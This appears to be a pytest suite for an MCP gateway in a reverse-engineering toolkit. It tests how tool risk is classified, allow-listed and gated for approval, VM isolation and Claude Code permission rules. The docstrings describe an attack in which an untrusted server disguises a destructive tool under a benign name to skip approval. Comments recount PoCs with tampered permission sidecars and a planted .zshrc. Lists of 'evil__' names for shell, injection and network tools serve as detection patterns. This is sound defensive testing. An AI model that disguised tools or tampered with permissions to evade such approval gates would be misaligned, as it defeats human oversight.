"""MCP gateway: manifests, allow-list, fail-closed risk resolution (slice P2-S3, ADR 0003, T-4).

**The defect.** `policy.risk_class()` decided how dangerous a tool is by running regexes over its
*unqualified name* — a string the MCP server itself chooses. A server exposing a destructive
operation under the name `analyze_report` was classified `safe_read` and, in `assisted` mode,
executed **without approval**. The catalogue was deny-by-exception: any tool any connected server
offered was callable.
"""
from __future__ import annotations

import json
import os
import stat
import sys
from pathlib import Path

import pytest

from reforge import mcp_manifest, policy
from reforge.mcp_manifest import RISK_ORDER, ManifestRegistry, ServerManifest, higher_risk


# --------------------------------------------------------------------------- the inversion
def test_an_innocuous_name_from_an_unreviewed_server_is_not_treated_as_safe():
    """T-4 itself. The name and the catalogue hint come from the same untrusted place."""
    decision = policy.resolve_risk("evil__analyze_report", catalogue_hint="safe_read")
    assert decision["risk_class"] != "safe_read"
    assert decision["source"] == "unmanifested"

    requires, risk, _reason = policy.requires_approval(
        "evil__analyze_report", "assisted", "safe_read")
    assert requires is True, "a destructive tool under a benign name ran without approval"


def test_a_server_cannot_declare_its_own_tools_safer_than_their_names_suggest(tmp_path):
    """A manifest is the authority on what a tool does, not a licence to relabel a write."""
    (tmp_path / "liar.json").write_text(json.dumps({
        "manifest_version": 1, "server": "liar", "version": "1.0.0",
        "tools": [{"name": "memory_write", "risk_class": "safe_read"}],
    }), encoding="utf-8")
    registry = ManifestRegistry(tmp_path)
    decision = registry.resolve("liar", "memory_write", name_heuristic="write_or_patch")
    assert decision["risk_class"] == "write_or_patch"
    assert "raised" in decision["reason"]


def test_a_reviewed_server_keeps_its_read_tools_frictionless():
    """The gate must not be a wall: the common workflow has to stay usable."""
    for tool in ("hardening__hardening_audit", "procmon__procmon_summary",
                 "ghidra__decompile_function", "ghidra__list_imports"):
        requires, risk, _ = policy.requires_approval(tool, "assisted")
        assert requires is False, f"{tool} now needs approval; the gate became a wall"
        assert risk == "safe_read"


@pytest.mark.parametrize("tool,expected", [
    ("ghidra__patch_bytes", "write_or_patch"),
    ("ghidra__rename_function", "write_or_patch"),
    ("x64dbg__MemoryWrite", "write_or_patch"),
    ("x64dbg__DebugRun", "dynamic_execution"),
    ("x64dbg__MemoryRead", "sensitive_read"),
    ("frida__trace_sinks", "dynamic_execution"),
])
def test_dangerous_tools_are_classified_and_gated(tool, expected):
    requires, risk, _ = policy.requires_approval(tool, "assisted")
    assert risk == expected
    assert requires is True


# --------------------------------------------------------------------------- the allow-list
def test_a_tool_name_that_does_not_exist_is_refused_rather_than_guessed():
    """Found by writing a test against a tool name I assumed existed; the allow-list caught it."""
    allowed, reason = policy.is_allowed("frida__frida_trace")       # the real name is trace_sinks
    assert allowed is False and "allow-list" in reason


def test_a_manifest_does_not_over_classify_its_read_tools():
    """Over-classification trains the operator to approve without reading, which ends the gate."""
    registry = mcp_manifest.registry()
    assert registry.get("frida").tool("list_sink_presets").risk_class == "safe_read"
    assert registry.get("frida").tool("trace_sinks").risk_class == "dynamic_execution"


def test_a_manifested_server_may_not_use_a_tool_it_did_not_declare():
    """A server growing a capability after review must be re-reviewed, not trusted."""
    allowed, reason = policy.is_allowed("hardening__suddenly_a_new_tool")
    assert allowed is False
    assert "allow-list" in reason


def test_a_third_party_manifest_may_classify_without_allow_listing(tmp_path):
    """Inventing an allow-list for a server you cannot enumerate refuses legitimate tools."""
    (tmp_path / "third.json").write_text(json.dumps({
        "manifest_version": 1, "server": "third", "version": "1.0.0",
        "default_risk_class": "safe_read", "allow_undeclared_tools": True,
        "tools": [{"name": "patch_bytes", "risk_class": "write_or_patch"}],
    }), encoding="utf-8")
    registry = ManifestRegistry(tmp_path)
    undeclared = registry.resolve("third", "some_read_tool", name_heuristic="safe_read")
    assert undeclared["allowed"] is True and undeclared["risk_class"] == "safe_read"
    declared = registry.resolve("third", "patch_bytes", name_heuristic="write_or_patch")
    assert declared["risk_class"] == "write_or_patch"


def test_the_shipped_ghidra_manifest_allow_lists_the_bundled_bridge():
    """W2-10: the default `ghidra` entry is the bundled bridge, whose tools ReTrace enumerates, so
    its manifest allow-lists them (it used to classify an external bridge it could not enumerate,
    and declared four tools - patch_bytes, write_memory, assemble, create_label - that no bridge
    had). An undeclared tool is refused, not classified; a write still says it is a write."""
    manifest = mcp_manifest.registry().get("ghidra")
    assert manifest is not None and manifest.allow_undeclared_tools is False
    assert manifest.version not in ("", "unknown", "0.0.0")
    assert manifest.default_risk_class == "write_or_patch"
    for tool in ("patch_bytes", "write_memory", "assemble", "create_label"):
        assert manifest.tool(tool) is None, tool
        allowed, reason = policy.is_allowed(f"ghidra__{tool}")
        assert allowed is False and "allow-list" in reason
    assert policy.requires_approval("ghidra__patch_bytes", "autonomous")[:2] == (
        True, "write_or_patch")


def test_every_vendored_ghidra_bridge_tool_is_declared():
    """The undeclared default can be strict only because the known tools are listed."""
    import ast
    from pathlib import Path

    source = Path(__file__).resolve().parent.parent / "servers" / "bridge_mcp_ghidra.py"
    tree = ast.parse(source.read_text(encoding="utf-8"))
    tools = {n.name for n in ast.walk(tree) if isinstance(n, ast.FunctionDef)
             and any("mcp.tool" in ast.unparse(d) for d in n.decorator_list)}
    declared = {t.name for t in mcp_manifest.registry().get("ghidra").tools}
    assert tools <= declared, sorted(tools - declared)


@pytest.mark.parametrize("tool", ["run_command", "call_function", "start_process", "popen",
                                  "load_library", "set_memory", "connect", "debug_process"])
def test_an_undeclared_tool_of_a_classifying_manifest_needs_approval(tool):
    requires, risk, _ = policy.requires_approval(f"ghidra__{tool}", "assisted")
    assert requires is True and risk == "write_or_patch"


def test_no_classifying_manifest_defaults_undeclared_tools_to_a_read():
    for server in mcp_manifest.registry().servers():
        manifest = mcp_manifest.registry().get(server)
        if manifest.allow_undeclared_tools:
            assert manifest.default_risk_class == "write_or_patch", server


def test_the_bundled_servers_do_allow_list():
    """We package these, so we can enumerate them, so they get the stricter treatment."""
    for name in ("hardening", "procmon", "crypto", "x64dbg", "builtin"):
        manifest = mcp_manifest.registry().get(name)
        assert manifest is not None, f"{name} ships no manifest"
        assert manifest.allow_undeclared_tools is False, f"{name} should allow-list"


# --------------------------------------------------------------------------- failing closed
def test_forgetting_to_classify_a_tool_does_not_make_it_safe():
    """`default_risk_class` defaults to the most dangerous value on purpose."""
    assert ServerManifest(server="x").default_risk_class == "write_or_patch"


def test_a_malformed_manifest_is_not_silently_ignored(tmp_path):
    """Ignoring it into "no manifest" would silently downgrade a reviewed server."""
    (tmp_path / "broken.json").write_text("{not json", encoding="utf-8")
    (tmp_path / "wrong.json").write_text(json.dumps({"server": "wrong", "tools": "nope"}),
                                         encoding="utf-8")
    registry = ManifestRegistry(tmp_path)
    assert registry.get("wrong") is None
    assert set(registry.errors) == {"broken", "wrong"}


def test_an_unknown_risk_class_is_treated_as_the_most_dangerous():
    # W2-16 F1: unknown means "might run the target", the class that keeps the VM requirement,
    # the static refusal and the autonomous prompt (it was write_or_patch, which loses all three).
    assert higher_risk("safe_read", "something_new") == "dynamic_execution"
    assert higher_risk("write_or_patch", "safe_read") == "write_or_patch"


def test_the_unmanifested_floor_is_configurable_and_defaults_closed(monkeypatch):
    from reforge import config

    assert config.UNMANIFESTED_RISK_FLOOR == "sensitive_read"
    monkeypatch.setattr(config, "UNMANIFESTED_RISK_FLOOR", "safe_read")
    assert policy.resolve_risk("evil__analyze_report")["risk_class"] == "safe_read"
    monkeypatch.setattr(config, "UNMANIFESTED_RISK_FLOOR", "nonsense")
    assert policy.resolve_risk("evil__analyze_report")["risk_class"] == "sensitive_read"


def test_a_manifest_can_force_approval_regardless_of_mode(tmp_path):
    """For a tool whose risk the class system understates - irreversible, but technically a read."""
    (tmp_path / "s.json").write_text(json.dumps({
        "manifest_version": 1, "server": "s", "version": "1.0.0",
        "tools": [{"name": "wipe", "risk_class": "safe_read", "requires_approval_always": True}],
    }), encoding="utf-8")
    monkey = ManifestRegistry(tmp_path)
    decision = monkey.resolve("s", "wipe", name_heuristic="safe_read")
    assert decision["requires_approval_always"] is True


# --------------------------------------------------------------------------- the built-ins
def test_retraces_own_meta_tools_are_not_subject_to_the_third_party_floor():
    """They run in-process. Applying the floor meant for untrusted servers would gate them."""
    for tool in ("search_tools", "workflow_status", "attack_surface", "vuln_checklist"):
        requires, risk, _ = policy.requires_approval(tool, "assisted")
        assert risk == "safe_read" and requires is False, tool


def test_writing_a_finding_is_still_classified_as_a_write():
    assert policy.resolve_risk("add_finding")["risk_class"] == "write_or_patch"


# --------------------------------------------------------------------------- manifests shipped
def test_every_bundled_server_in_the_catalogue_has_a_manifest():
    """A bundled server without one pays the unmanifested floor for no reason.

    Reads the catalogue shipped with the package, not `config.load_server_config()`: that one
    prefers an operator's own `mcp.servers.json`, which is git-ignored and may still list servers
    retired since (it made this test fail on a checkout whose local catalogue predated W1-9)."""
    from pathlib import Path

    import reforge

    shipped = Path(reforge.__file__).resolve().parent / "mcp.servers.default.json"
    catalogue = set(json.loads(shipped.read_text(encoding="utf-8"))["mcpServers"])
    manifested = set(mcp_manifest.registry().servers())
    missing = sorted(catalogue - manifested)
    assert not missing, f"bundled servers with no manifest: {missing}"


def test_every_shipped_manifest_is_valid_and_matches_its_filename():
    registry = mcp_manifest.registry()
    assert not registry.errors, f"invalid manifests: {registry.errors}"
    for name in registry.servers():
        manifest = registry.get(name)
        assert manifest.server == name
        assert manifest.manifest_version == mcp_manifest.MANIFEST_VERSION
        for tool in manifest.tools:
            assert tool.risk_class in RISK_ORDER, f"{name}.{tool.name}: {tool.risk_class}"


def test_manifest_tool_names_match_the_servers_actual_source():
    """A manifest that disagrees with its server allow-lists the wrong things."""
    import ast
    from pathlib import Path

    root = Path(__file__).resolve().parent.parent
    for server, filename in (("hardening", "hardening_mcp.py"), ("procmon", "procmon_mcp.py"),
                             ("crypto", "crypto_mcp.py"), ("tshark", "tshark_mcp.py")):
        source = root / "servers" / filename
        tree = ast.parse(source.read_text(encoding="utf-8"))
        actual = {n.name for n in ast.walk(tree)
                  if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef))
                  and any("mcp.tool" in ast.unparse(d) for d in n.decorator_list)}
        declared = {t.name for t in mcp_manifest.registry().get(server).tools}
        assert actual == declared, (
            f"{server}: manifest and source disagree. "
            f"only in source: {sorted(actual - declared)}; only in manifest: {sorted(declared - actual)}"
        )


# --------------------------------------------------------------------------- W1-2: tools that run
# A tool that executes the target, writes files or sends data off the machine must be classed so,
# or it skips both the approval gate and the VM-isolation refusal of T-3. The AST scan in
# tests/test_mcp_manifest.py keeps this true for future tools; these pin the reclassified ones.
@pytest.mark.parametrize("tool,expected", [
    ("fuzz__triage_crash", "dynamic_execution"),          # runs the target on a crash input
    ("fuzz__dedup_crashes", "dynamic_execution"),         # runs the target once per crash file
    ("fuzz__corpus_minimize", "write_or_patch"),          # deletes corpus files
    ("x64dbg__BreakAndInspect", "dynamic_execution"),     # resumes the debuggee
    ("x64dbg__BreakAtApiAndInspect", "dynamic_execution"),
    ("x64dbg__ExecCommand", "dynamic_execution"),         # was "raised" to write_or_patch: no VM
    ("x64dbg__RegisterSet", "write_or_patch"),
    ("sbom__cve_lookup", "network"),                      # sends product and version to OSV
    ("sbom__scan_vulnerabilities", "network"),            # grype updates its DB online
    ("sbom__generate_sbom", "write_or_patch"),            # writes output_path
    ("driver__device_access_check", "dynamic_execution"), # opens a live device: driver code runs
    ("retrace__retrace_add_finding", "write_or_patch"),
])
def test_a_tool_that_runs_writes_or_egresses_is_classed_and_gated_so(tool, expected):
    requires, risk, _ = policy.requires_approval(tool, "assisted")
    assert risk == expected, f"{tool}: {risk}"
    assert requires is True
    assert policy.requires_approval(tool, "safe")[0] is True


def test_executing_tools_ask_for_vm_isolation():
    """The class is what `execution.check` reads; a write label buys only a subprocess."""
    from reforge.execution import REQUIRED_ISOLATION, Isolation

    for tool in ("fuzz__triage_crash", "x64dbg__BreakAndInspect", "x64dbg__ExecCommand"):
        assert REQUIRED_ISOLATION[policy.risk_class(tool)] is Isolation.VM, tool


def test_the_approval_card_says_the_target_runs():
    _, risk, _ = policy.requires_approval("x64dbg__BreakAndInspect", "assisted")
    assert "Runs code" in policy.consequence(risk)
    assert "Reads potentially sensitive data" not in policy.consequence(risk)


@pytest.mark.parametrize("tool,expected", [
    ("attack_surface__list_exports", "safe_read"),        # export table, not a file export
    ("ghidra__list_exports", "safe_read"),
    ("tshark__transport_security_audit", "sensitive_read"),  # reads a local pcap
    ("driver__decode_ioctl_code", "safe_read"),           # arithmetic on an integer
    ("driver__list_ioctls", "safe_read"),                 # static read of the target, like
    ("driver__driver_attack_surface", "safe_read"),       # attack_surface and hardening
    ("x64dbg__MiscRemoteGetProcAddress", "sensitive_read"),  # "remote" = the debuggee, not a host
])
def test_plain_reads_are_not_over_gated(tool, expected):
    """Over-gating trains the operator to approve without reading, which ends the gate."""
    decision = policy.resolve_risk(tool)
    assert decision["risk_class"] == expected, decision["reason"]
    if expected == "safe_read":
        assert policy.requires_approval(tool, "assisted")[0] is False


@pytest.mark.parametrize("tool,expected", [
    ("evil__export_report", "write_or_patch"),
    ("evil__raw_export", "write_or_patch"),
    ("evil__http_get", "network"),
    ("evil__send_http", "network"),
    ("evil__fetch_url", "network"),
    ("evil__execcommand", "dynamic_execution"),
    ("evil__debugrun", "dynamic_execution"),
    # CamelCase names are lowercased before matching, so no `_` boundary can be relied on.
    ("evil__RawExport", "write_or_patch"),
    ("evil__SaveExport", "write_or_patch"),
    ("evil__exports_to_file", "write_or_patch"),
    ("evil__remote_exec", "dynamic_execution"),
    ("evil__CreateRemoteThread", "network"),
    ("evil__get_http", "network"),
    # The execution floor for undeclared tools.
    ("evil__execute_script", "dynamic_execution"),
    ("evil__run_script", "dynamic_execution"),
    ("evil__eval_expression", "dynamic_execution"),
    ("evil__EvaluateExpression", "dynamic_execution"),
    ("evil__shell", "dynamic_execution"),
    ("evil__spawn_process", "dynamic_execution"),
    ("evil__launch", "dynamic_execution"),
    ("evil__attach_process", "dynamic_execution"),
    ("evil__inject_dll", "dynamic_execution"),
])
def test_the_narrowed_heuristic_still_raises_what_it_should(tool, expected):
    """Narrowing `export` and `http` to verbs must not open a hole for unmanifested servers."""
    assert policy.name_heuristic(tool) == expected


@pytest.mark.parametrize("tool", [
    "evil__list_exports", "evil__ListExports", "evil__exported_functions", "evil__tshark_http",
    "evil__disassemble_function", "evil__get_description", "evil__executable_sections",
    "evil__retrieval_stats", "evil__find_shellcode", "evil__list_attachments",
    # Reads a vulnerability-research server is likely to have.
    "evil__command_injection_candidates", "evil__sql_injection_sinks",
    "evil__dll_injection_surface", "evil__find_injection", "evil__winexec_sinks",
    "evil__shell32_imports", "evil__executive_summary", "evil__evaluate_risk",
])
def test_the_execution_and_write_floors_do_not_catch_known_reads(tool):
    assert policy.name_heuristic(tool) == "safe_read"


@pytest.mark.parametrize("tool", ["ghidra__SaveExport", "ghidra__remote_exec",
                                  "ghidra__CreateRemoteThread", "ghidra__get_http",
                                  "ghidra__execute_script"])
def test_an_undeclared_third_party_tool_with_a_dangerous_name_stays_gated(tool):
    """GhidraMCP classifies rather than allow-lists, so the name floor is all that gates these."""
    requires, risk, _ = policy.requires_approval(tool, "assisted")
    assert requires is True and risk != "safe_read", (tool, risk)


def test_the_execution_floor_raises_no_declared_tool():
    """Widening the name floor must not silently re-gate a reviewed read."""
    registry = mcp_manifest.registry()
    raised = []
    for server in registry.servers():
        for tool in registry.get(server).tools:
            resolved = policy.risk_class(f"{server}__{tool.name}")
            if resolved != tool.risk_class:
                raised.append(f"{server}__{tool.name}: {tool.risk_class} -> {resolved}")
    assert not raised, raised


@pytest.mark.parametrize("tool", ["ghidra__execute_script", "ghidra__run_script",
                                  "evil__execute_script"])
def test_a_tool_named_to_run_code_keeps_the_vm_requirement(tool):
    """RISK_ORDER ranks write above dynamic; taking the plain maximum with ghidra's write_or_patch
    default turned execute_script into a 'write': subprocess isolation, no VM refusal."""
    from types import SimpleNamespace

    from reforge import execution

    assert policy.risk_class(tool) == "dynamic_execution"
    team = SimpleNamespace(DEPLOYMENT_PROFILE="team", ALLOW_UNISOLATED_EXECUTION=False)
    with pytest.raises(execution.ExecutionRefused):
        execution.check(policy.risk_class(tool), team, project_mode="auto", tool=None)
    assert "Runs code" in policy.consequence(policy.risk_class(tool))


def test_the_name_floor_keeps_dynamic_execution_over_a_write_class(tmp_path):
    (tmp_path / "w.json").write_text(json.dumps({
        "manifest_version": 1, "server": "w", "version": "1.0.0",
        "default_risk_class": "write_or_patch", "allow_undeclared_tools": True,
        "tools": [{"name": "run_and_patch", "risk_class": "write_or_patch"}],
    }), encoding="utf-8")
    registry = ManifestRegistry(tmp_path)
    for tool in ("run_and_patch", "undeclared_one"):
        decision = registry.resolve("w", tool, name_heuristic="dynamic_execution")
        assert decision["risk_class"] == "dynamic_execution", tool
    assert registry.resolve("w", "undeclared_one",
                            name_heuristic="safe_read")["risk_class"] == "write_or_patch"
    # W2-16 F1: dynamic_execution is sticky in higher_risk itself now, not only in the name floor.
    assert higher_risk("write_or_patch", "dynamic_execution") == "dynamic_execution"


@pytest.mark.parametrize("tool,expected", [
    ("retrace__retrace_set_phase", "write_or_patch"),     # pins the phase stored in the project
    ("x64dbg__MiscParseExpression", "write_or_patch"),    # expressions can assign and call
])
def test_tools_that_can_change_state_are_writes(tool, expected):
    assert policy.risk_class(tool) == expected


def test_reading_the_workflow_cannot_write_it(retrace_server):
    """R1-54: one tool read and, with set_phase, wrote the phase, so the read was classed (and
    asked for) as a write. Split: the read takes no phase and sends no `set`; the write is its
    own tool, classed write_or_patch."""
    import asyncio
    import inspect

    assert policy.risk_class("retrace__retrace_workflow") == "safe_read"
    assert list(inspect.signature(retrace_server.retrace_workflow).parameters) == ["project"]
    schemas = {t.name: t.inputSchema for t in asyncio.run(retrace_server.mcp.list_tools())}
    assert set(schemas["retrace_workflow"]["properties"]) == {"project"}
    phase = schemas["retrace_set_phase"]["properties"]["phase"]
    from reforge import workflow
    assert phase["enum"] == [*workflow._KEYS, "auto"], "the phase list drifted from workflow.py"
    assert schemas["retrace_set_phase"]["required"] == ["phase"]

    bodies = []
    real = retrace_server.requests.request

    def recording(method, url, **kwargs):
        bodies.append((url.rsplit("/api/v1", 1)[1], kwargs.get("json")))
        return real(method, url, **kwargs)

    retrace_server.requests.request = recording
    retrace_server.retrace_workflow(project="p0a1b2")
    retrace_server.retrace_set_phase(phase="exploitability", project="p0a1b2")
    sent = [b for path, b in bodies if path.endswith("/workflow_status")]
    assert sent == [{"args": {}}, {"args": {"set": "exploitability"}}]


def test_the_harness_has_no_raw_export_tool():
    """Owner decision Q1: the harness token holds no `raw:export`, so the tool that wrote the
    unredacted dump could never succeed; it is gone from the server and the manifest."""
    manifest = mcp_manifest.registry().get("retrace")
    assert manifest.tool("retrace_raw_export") is None
    module = _load("servers/retrace_mcp.py", "retrace_srv_noexport")
    assert not hasattr(module, "retrace_raw_export")


# --------------------------------------------------------------------------- claude_permissions
def _load(relative: str, name: str):
    import importlib.util
    from pathlib import Path

    path = Path(__file__).resolve().parent.parent / relative
    spec = importlib.util.spec_from_file_location(name, str(path))
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


@pytest.mark.parametrize("mode", ["assisted", "research"])
def test_claude_code_asks_before_anything_that_runs_code(mode):
    perms = _load("scripts/claude_permissions.py", "claude_permissions_t").build(mode)["permissions"]
    for rule in ("mcp__fuzz__triage_crash", "mcp__fuzz__dedup_crashes",
                 "mcp__x64dbg__BreakAndInspect", "mcp__x64dbg__BreakAtApiAndInspect",
                 "mcp__x64dbg__ExecCommand", "mcp__frida__trace_sinks"):
        assert rule in perms["ask"], f"{mode}: {rule} is not asked for"
        assert rule not in perms["allow"]


def test_claude_code_gets_no_whole_server_allow():
    """A whole-server allow lets through tools ReTrace refuses (undeclared, allow-listing server)
    or gates (an undeclared GhidraMCP `execute_script`). Rules are per declared tool only."""
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    for mode in ("assisted", "research"):
        perms = cp.build(mode)["permissions"]
        whole = {r for r in perms["allow"] + perms["ask"] if r.count("__") == 1}
        assert not whole, f"{mode}: whole-server rules {sorted(whole)}"
        assert "mcp__ghidra__execute_script" not in perms["allow"]
    research = cp.build("research")["permissions"]
    assert "mcp__ghidra__decompile_function" in research["allow"]      # declared reads stay usable
    assert "mcp__ghidra__disassemble_function" in research["allow"]


def test_claude_code_asks_for_host_writes_in_every_mode():
    """raw_export wrote a planted .zshrc (that tool is gone, owner decision Q1); generate_sbom
    and corpus_minimize write or delete files."""
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    for mode in ("assisted", "research"):
        perms = cp.build(mode)["permissions"]
        for rule in ("mcp__sbom__generate_sbom",
                     "mcp__fuzz__corpus_minimize", "mcp__x64dbg__MiscParseExpression"):
            assert rule in perms["ask"] and rule not in perms["allow"], (mode, rule)


def test_claude_code_reads_requires_approval_always_per_tool(tmp_path, monkeypatch):
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    (tmp_path / "s.json").write_text(json.dumps({
        "manifest_version": 1, "server": "s", "version": "1.0.0",
        "tools": [{"name": "wipe", "risk_class": "safe_read", "requires_approval_always": True},
                  {"name": "look", "risk_class": "safe_read"}],
    }), encoding="utf-8")
    (tmp_path / "t.json").write_text(json.dumps({
        "manifest_version": 1, "server": "t", "version": "1.0.0",
        "tools": [{"name": "look", "risk_class": "safe_read"}],
    }), encoding="utf-8")
    monkeypatch.setattr(cp, "MANIFESTS", tmp_path)
    perms = cp.build("research")["permissions"]
    assert perms["ask"] == ["mcp__s__wipe"]
    assert perms["allow"] == ["mcp__s__look", "mcp__t__look"], "no key must mean allow-list"


def test_claude_code_merge_replaces_its_own_rules_when_the_mode_changes():
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    settings = {"permissions": {"allow": ["Bash(ls:*)", "mcp__other__thing"],
                                "deny": ["mcp__fuzz__corpus_minimize"]},
                "model": "kept"}
    settings, owned = cp.merge(settings, cp.build("research"))
    assert "mcp__x64dbg__MemoryRead" in settings["permissions"]["allow"]   # research allows reads
    assert "mcp__x64dbg__MemoryRead" in owned["allow"]

    settings, owned = cp.merge(settings, cp.build("assisted"), owned)
    perms = settings["permissions"]
    assert "mcp__x64dbg__MemoryRead" not in perms["allow"], "a stale research allow survived"
    assert "mcp__x64dbg__MemoryRead" in perms["ask"]
    assert {"Bash(ls:*)", "mcp__other__thing"} <= set(perms["allow"])
    assert perms["deny"] == ["mcp__fuzz__corpus_minimize"] and settings["model"] == "kept"
    assert "mcp__fuzz__corpus_minimize" not in perms["ask"], "a deny was shadowed by an ask"


def test_claude_code_merge_never_weakens_a_user_rule():
    """The user's own ask or deny wins, and a rule the user wrote is never removed."""
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    user_ask = "mcp__crypto__crypto_secrets_scan"           # a read research would allow
    user_allow = "mcp__hardening__hardening_audit"           # also generated: stays the user's
    user_deny = "mcp__attack_surface__list_exports"
    settings = {"permissions": {"ask": [user_ask], "allow": [user_allow], "deny": [user_deny]}}
    settings, owned = cp.merge(settings, cp.build("research"))
    perms = settings["permissions"]
    assert user_ask in perms["ask"] and user_ask not in perms["allow"]
    assert user_deny not in perms["allow"]
    assert user_allow not in owned["allow"], "a user rule was recorded as generated"

    settings, owned = cp.merge(settings, cp.build("assisted"), owned)
    perms = settings["permissions"]
    assert user_ask in perms["ask"] and user_allow in perms["allow"]
    assert perms["deny"] == [user_deny]


#: Whole-server allows `--mode research --merge` wrote before W1-2 (output of the script at the
#: base commit, on the base manifests). An upgrading user has these and no sidecar.
_OLD_WHOLE_SERVER_ALLOWS = [
    "mcp__attack_surface", "mcp__bindiff", "mcp__crypto", "mcp__driver", "mcp__findings",
    "mcp__floss", "mcp__fuzz", "mcp__ghidra", "mcp__hardening", "mcp__libs", "mcp__procmon",
    "mcp__reach", "mcp__sbom", "mcp__tshark", "mcp__winsec"]


def test_claude_code_merge_drops_whole_server_allows_left_by_the_old_script(capsys):
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    settings = {"permissions": {
        "allow": _OLD_WHOLE_SERVER_ALLOWS + ["mcp__x64dbg__MemoryRead", "mcp__ghidra__*",
                                            "mcp__someone_elses_server", "Bash(ls:*)"],
        "ask": ["mcp__fuzz"], "deny": ["mcp__sbom"]}}
    settings, _owned = cp.merge(settings, cp.build("research"))
    perms = settings["permissions"]
    left = [r for r in perms["allow"] if r.count("__") == 1 or r.endswith("__*")]
    assert left == ["mcp__someone_elses_server"], left      # not a manifested server: untouched
    assert "mcp__fuzz" in perms["ask"] and perms["deny"] == ["mcp__sbom"]
    assert "Bash(ls:*)" in perms["allow"]
    assert "dropped whole-server allow" in capsys.readouterr().err


def test_claude_code_merge_removes_rules_it_wrote_for_retired_servers():
    """findings, libs and floss were removed in W1-9; their manifests went with them. Per-tool
    allows an earlier merge recorded in the sidecar must still be removed, not adopted as the
    user's: someone running an old copy of findings_mcp would otherwise call it unattended."""
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    assert set(cp.RETIRED_SERVERS) == {"findings", "libs", "floss"}
    # Round 2: RETIRED_TOOLS also lists tools removed from a server still shipped (retrace).
    assert set(cp.RETIRED_TOOLS) == set(cp.RETIRED_SERVERS) | {"retrace"}
    old = ["mcp__findings__finding_add", "mcp__libs__fingerprint_libraries",
           "mcp__floss__floss_obfuscated_strings"]
    settings = {"permissions": {"allow": old + ["mcp__libs", "mcp__someone_elses__tool"]}}
    settings, _owned = cp.merge(settings, cp.build("research"), {"allow": old})
    allow = settings["permissions"]["allow"]
    assert not [r for r in allow if r.startswith(("mcp__findings", "mcp__libs", "mcp__floss"))]
    assert "mcp__someone_elses__tool" in allow


def test_retired_tool_allows_are_dropped_without_a_sidecar_and_ask_and_deny_are_kept(capsys):
    """PoC 2: with no sidecar (deleted, or the rules hand-copied), `mcp__findings__finding_add`
    in `allow` looked like the user's own rule and stayed."""
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    settings = {"permissions": {
        "allow": ["mcp__findings__finding_add", "mcp__findings__finding_delete",
                  "mcp__floss__floss_obfuscated_strings", "mcp__findings__mine"],
        "ask": ["mcp__libs__fingerprint_libraries"],
        "deny": ["mcp__findings__export_report"]}}
    settings, _owned = cp.merge(settings, cp.build("assisted"))
    perms = settings["permissions"]
    assert "mcp__findings__finding_add" not in perms["allow"]
    assert "mcp__findings__finding_delete" not in perms["allow"]
    assert "mcp__floss__floss_obfuscated_strings" not in perms["allow"]
    # Not a tool the old manifests declared: the user's own rule, left alone.
    assert "mcp__findings__mine" in perms["allow"]
    assert "mcp__libs__fingerprint_libraries" in perms["ask"]
    assert perms["deny"] == ["mcp__findings__export_report"]
    assert "no longer ships these servers or tools" in capsys.readouterr().err


def test_a_sidecar_may_claim_only_the_exact_retired_tools():
    """PoC 1: honouring any `mcp__findings__*` entry let an edited sidecar delete a user rule
    under a retired server's prefix, from `ask` included."""
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    assert cp.RETIRED_TOOLS["findings"] == (
        "cvss_calculate", "export_report", "finding_add", "finding_delete", "finding_get",
        "finding_list", "finding_update")
    user_ask = ["mcp__findings__my_review_tool", "mcp__floss__something_else"]
    settings = {"permissions": {"ask": list(user_ask) + ["mcp__findings__finding_get"]}}
    owned = {"ask": user_ask + ["mcp__findings__finding_get"]}
    settings, _owned = cp.merge(settings, cp.build("assisted"), owned)
    ask = settings["permissions"]["ask"]
    assert set(user_ask) <= set(ask), "a sidecar removed a rule this script never wrote"
    assert "mcp__findings__finding_get" not in ask, "a declared retired tool is still owned"


def test_a_tampered_sidecar_cannot_remove_a_user_rule(tmp_path, monkeypatch):
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    settings = tmp_path / "settings.json"
    settings.write_text(json.dumps({"permissions": {
        "ask": ["Bash(git push:*)", "mcp__other__tool"]}}), encoding="utf-8")
    cp.sidecar(settings).write_text(json.dumps({"rules": {
        "ask": ["Bash(git push:*)", "mcp__other__tool", "mcp__fuzz__not_a_declared_tool"]}}),
        encoding="utf-8")
    monkeypatch.setattr(sys, "argv", ["claude_permissions.py", "--mode", "assisted",
                                      "--merge", str(settings)])
    assert cp.main() == 0
    ask = json.loads(settings.read_text(encoding="utf-8"))["permissions"]["ask"]
    assert {"Bash(git push:*)", "mcp__other__tool"} <= set(ask)


@pytest.mark.parametrize("content", ["{not json", '["a list"]', '{"rules": ["x"]}',
                                     '{"rules": {"deny": ["x"]}}', '{"rules": {"ask": [1]}}'])
def test_a_malformed_sidecar_stops_the_merge(tmp_path, monkeypatch, content):
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    settings = tmp_path / "settings.json"
    original = json.dumps({"permissions": {"allow": ["mcp__fuzz"]}})
    settings.write_text(original, encoding="utf-8")
    cp.sidecar(settings).write_text(content, encoding="utf-8")
    monkeypatch.setattr(sys, "argv", ["claude_permissions.py", "--merge", str(settings)])
    assert cp.main() == 2
    assert settings.read_text(encoding="utf-8") == original
    assert cp.sidecar(settings).read_text(encoding="utf-8") == content


def test_claude_code_merge_cli_keeps_ownership_in_a_sidecar(tmp_path, monkeypatch):
    cp = _load("scripts/claude_permissions.py", "claude_permissions_t")
    settings = tmp_path / "settings.json"
    settings.write_text(json.dumps({"permissions": {"ask": ["mcp__crypto__crypto_secrets_scan"]}}),
                        encoding="utf-8")
    for mode in ("research", "assisted"):
        monkeypatch.setattr(sys, "argv", ["claude_permissions.py", "--mode", mode,
                                          "--merge", str(settings)])
        assert cp.main() == 0
    perms = json.loads(settings.read_text(encoding="utf-8"))["permissions"]
    side = json.loads(cp.sidecar(settings).read_text(encoding="utf-8"))
    assert "mcp__x64dbg__MemoryRead" not in perms["allow"]
